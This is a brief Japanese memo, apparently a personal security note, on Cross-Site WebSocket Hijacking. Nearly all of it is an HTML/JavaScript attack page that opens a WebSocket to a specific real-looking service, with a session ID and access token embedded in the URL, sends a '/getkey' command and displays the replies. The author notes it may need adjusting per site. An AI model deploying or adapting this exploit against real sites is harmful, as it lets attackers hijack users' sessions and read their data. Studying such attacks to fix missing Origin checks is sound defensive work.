# WebSocketハイジャック/Cross-Site WebSocket Hijacking

WebSocketにOriginアクセス制限がない場合クロスオリジンでいろいろできる

## 攻撃コード (サイトによって調整が必要な気が)

```
<body>
<script>
//GETリクエストでHTTP/1.1 101 Switching Protocolsの流れは wss://にアクセスさせることでよしなにしてくれる
var uri =  "wss://webswitcher.bedore.jp/socket.io/?session_id=dac4be84-7e2e-456d-a7c6-f07154830961&access_token=50d2473bf8434770&api_version=2&userAgent=Mozilla%2F5.0%20(Windows%20NT%2010.0%3B%20Win64%3B%20x64)%20AppleWebKit%2F537.36%20(KHTML%2C%20like%20Gecko)%20Chrome%2F91.0.4472.114%20Safari%2F537.36&language=ja&screenResolution=1800x1100&EIO=3&transport=websocket";
var ws  = new WebSocket(uri);
//メッセージが到着
ws.onmessage = function(message) {
	alert(message.data);
	//なんかあったらパースする
	var data = JSON.parse(message.data);
}
//接続した際JSONに変換してtextを送信
ws.onopen=()=>ws.send(JSON.stringify({text:"/getkey"}));
</script>
</body>
</html>
```